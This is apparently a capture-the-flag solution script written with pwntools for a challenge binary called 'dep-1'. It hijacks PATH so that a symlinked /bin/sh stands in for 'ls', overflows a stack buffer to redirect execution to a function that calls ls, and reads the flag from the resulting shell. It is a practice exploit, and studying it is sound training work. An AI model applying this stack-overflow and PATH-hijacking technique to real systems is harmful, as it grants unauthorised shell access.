from pwn import *
import os, re

elf = ELF("./dep-1")

# Symbolic link to make the program run /bin/sh instead of ls
if not os.path.exists('./ls'):
    os.symlink('/bin/sh' , './ls')

io = elf.process(env={"PATH" : ".:" + os.environ["PATH"]})

# Address of the function that executes ls
some_func_addr = p32(elf.symbols['some_function'])

# Reach the return pointer and overwrite with address of some_function
payload = cyclic(140)
payload += some_func_addr
io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
